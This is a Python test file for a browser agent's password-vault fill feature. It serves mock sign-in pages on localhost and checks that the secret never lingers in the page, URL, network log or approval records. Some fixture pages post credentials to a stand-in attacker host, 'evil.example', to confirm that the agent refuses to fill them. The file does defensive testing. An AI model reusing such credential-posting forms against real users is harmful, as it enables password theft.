"""co vault fill on real sign-in pages in the installed Chrome: it signs in, and the value is nowhere afterwards.

The pages are served on 127.0.0.1. The entry, the owner's answer and the Keychain are made up.
"""

import json
import threading
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from urllib.parse import parse_qs, quote

import pytest

from connectonion import environment
from connectonion.cli.browser_agent import vault_fill
from connectonion.rem import vault
from connectonion.useful_tools.browser_tools._async_browser import ASYNC_BROWSER_AVAILABLE, AsyncBrowserCore
from connectonion.useful_tools.browser_tools.chrome_finder import find_system_chrome
from connectonion.vault import ask
from connectonion.vault.entries import Entry

pytestmark = [
    pytest.mark.skipif(not ASYNC_BROWSER_AVAILABLE or not find_system_chrome(), reason="needs Google Chrome"),
    pytest.mark.timeout(180),
]

SECRET = "made up/Secret&42"
FIELDS = '<input name="user" autocomplete="username"><input name="pw" type="password">'
PAGES = {
    "/plain": f'<form method="post" action="/session">{FIELDS}<button>Sign in</button></form>',
    "/name-first": '<form method="post" action="/name"><input name="email"><button>Next</button></form>',
    # A page that stays: it says no, keeps the form, and copies the value into the attribute as React does.
    "/stays": f"""<form>{FIELDS}<button>Sign in</button><p id=said></p></form><script>
        const form = document.forms[0], pw = form.elements.pw;
        pw.addEventListener('input', () => pw.setAttribute('value', pw.value));
        form.addEventListener('submit', async event => {{ event.preventDefault();
            await fetch('/api/session?p=' + encodeURIComponent(pw.value), {{method: 'POST', body: pw.value}});
            document.querySelector('#said').textContent = 'Wrong password'; }});</script>""",
    # Signs in without a form or a new page, inside a shadow root.
    "/app": """<div id=app></div><script>
        const root = document.querySelector('#app').attachShadow({mode: 'open'});
        root.innerHTML = '<input name=login><input type=password>';
        root.querySelector('[type=password]').addEventListener('keydown', event => {
            if (event.key === 'Enter') { root.innerHTML = '<h1>Invoices</h1>'; history.pushState(null, '', '/invoices'); }});
        </script>""",
    "/in-address": f'<form action="/search">{FIELDS}<button>Sign in</button></form>',
    "/get": f'<form method="get" action="/search">{FIELDS}<button>Sign in</button></form>',
    "/elsewhere": f'<form method="post" action="https://evil.example/">{FIELDS}<button>Sign in</button></form>',
    "/button-elsewhere": f'<form method="post">{FIELDS}<button formaction="//evil.example/">Sign in</button></form>',
    "/new": f'<form method="post">{FIELDS}<input type="password" name="again"><button>Join</button></form>',
    "/framed": '<iframe src="/plain"></iframe>',
}


class Site(BaseHTTPRequestHandler):
    timeout = 5  # Chrome opens connections it never uses

    def log_message(self, *args):
        pass

    def _html(self, body, code=200):
        self.send_response(code)
        self.send_header("Content-Type", "text/html")
        self.end_headers()
        self.wfile.write(f"<!doctype html><title>Acme</title>{body}".encode())

    def do_GET(self):
        path = self.path.split("?")[0]
        self._html(PAGES.get(path, f"<h1>Page {path}</h1>"))

    def do_POST(self):
        body = self.rfile.read(int(self.headers["Content-Length"])).decode()
        sent = {key: value[0] for key, value in parse_qs(body).items()}
        self.server.got.append((self.path.split("?")[0], sent if sent else body))
        if self.path == "/name":
            self._html(f'<form method="post" action="/session"><p>{sent["email"]}</p>'
                       '<input type="password" name="pw"><button>Sign in</button></form>')
        elif self.path == "/session" and sent.get("pw") == SECRET:
            self.send_response(303)
            self.send_header("Location", "/invoices")
            self.end_headers()
        else:
            self._html("no", 401)


@pytest.fixture
def acme(monkeypatch, tmp_path):
    server = ThreadingHTTPServer(("127.0.0.1", 0), Site)
    server.daemon_threads = False  # so server_close() waits for them
    server.got = []
    serving = threading.Thread(target=server.serve_forever, daemon=True)
    serving.start()
    server.address = f"http://127.0.0.1:{server.server_port}"
    monkeypatch.setattr(vault_fill.entries, "get", lambda name: Entry(name, "Acme", "mira", server.address))
    monkeypatch.setattr(ask, "ask", lambda *question: ask.YES)
    monkeypatch.setattr(vault, "get", lambda name: SECRET)
    monkeypatch.setattr(environment, "global_config_dir", lambda: tmp_path)
    monkeypatch.setenv("CO_BROWSER_PROFILE_DIR", str(tmp_path / "profile"))
    yield server
    server.shutdown()
    server.server_close()
    serving.join()
    for thread in threading.enumerate():  # on Python 3.11 asyncio waits for the browser's driver in a thread
        if thread.name.startswith("asyncio-waitpid"):
            thread.join(timeout=20)


async def _nowhere(browser, tmp_path):
    """The value, as typed or as an address has it, is in nothing an agent can read from this tab."""
    held = await browser.page.evaluate("""() => { const out = [];
        const walk = root => { for (const el of root.querySelectorAll('*')) {
            out.push(el.value || '', el.getAttribute('value') || ''); if (el.shadowRoot) walk(el.shadowRoot); } };
        walk(document); return out.join('|') + document.documentElement.outerHTML + location.href; }""")
    readable = held + await browser.get_text() + repr(browser._network._by_tab) + repr(browser._network._har)
    record = tmp_path / "approvals.jsonl"
    readable += record.read_text() if record.exists() else ""
    for form in (SECRET, quote(SECRET, safe=""), json.dumps(SECRET), "Secret"):
        assert form not in readable


async def _filled(browser, acme, path):
    await browser.go_to(acme.address + path)
    acme.got.clear()
    return await vault_fill.run(browser, ["acme-mira", "get the invoice"], {"who": "me", "purpose": "invoices"})


@pytest.mark.asyncio
async def test_signing_in_leaves_the_value_nowhere(acme, tmp_path):
    browser = AsyncBrowserCore(headless=True, use_mock_keychain=True)
    try:
        await browser.open_browser()
        browser._bind_session("billing")
        browser._tab_meta["billing"] = {"who": "me", "purpose": "invoices"}
        browser._network.har_start("billing", "all")

        for path, requests in (
            ("/plain", [("/session", {"user": "mira", "pw": SECRET})]),
            ("/name-first", [("/name", {"email": "mira"}), ("/session", {"pw": SECRET})]),
            ("/app", []),
        ):
            ok, text = await _filled(browser, acme, path)
            assert ok is True, (path, text)
            assert "/invoices" in text and acme.got == requests, path
            await _nowhere(browser, tmp_path)

        ok, text = await _filled(browser, acme, "/stays")
        assert ok is False and "still asks for the password" in text
        assert acme.got == [("/api/session", SECRET)]
        assert "Wrong password" in await browser.get_text()
        await _nowhere(browser, tmp_path)

        ok, text = await _filled(browser, acme, "/in-address")
        assert ok is False and "change this password" in text
        await _nowhere(browser, tmp_path)
    finally:
        await browser.close()


@pytest.mark.asyncio
async def test_a_form_that_is_not_this_sites_sign_in_gets_nothing(acme, monkeypatch):
    monkeypatch.setattr(ask, "ask", lambda *question: pytest.fail("the owner is not asked"))
    monkeypatch.setattr(vault, "get", lambda name: pytest.fail("the Keychain is not opened"))
    browser = AsyncBrowserCore(headless=True, use_mock_keychain=True)
    try:
        await browser.open_browser()
        browser._bind_session("billing")
        browser._tab_meta["billing"] = {"who": "me", "purpose": "invoices"}
        for path, why in (("/elsewhere", "another site"), ("/button-elsewhere", "another site"),
                          ("/get", "page's address"), ("/new", "new password"),
                          ("/framed", "no sign-in form"), ("/invoices", "no sign-in form")):
            ok, text = await _filled(browser, acme, path)
            assert ok is False and why in text, (path, text)
            assert acme.got == []
    finally:
        await browser.close()
